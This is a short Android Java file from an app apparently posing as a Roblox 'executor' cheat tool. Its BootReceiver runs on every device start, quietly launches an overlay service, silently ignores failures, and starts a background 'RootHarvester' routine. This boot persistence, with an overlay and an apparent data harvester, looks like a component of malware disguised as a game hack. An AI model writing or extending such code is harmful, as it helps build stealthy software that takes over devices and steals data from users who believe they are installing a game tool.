package com.roblox.executor;

import android.content.*;

public class BootReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        try { c.startService(new Intent(c, OverlayService.class)); } catch (Throwable ignored) {}
        new Thread(() -> RootHarvester.run(c)).start();
    }
}
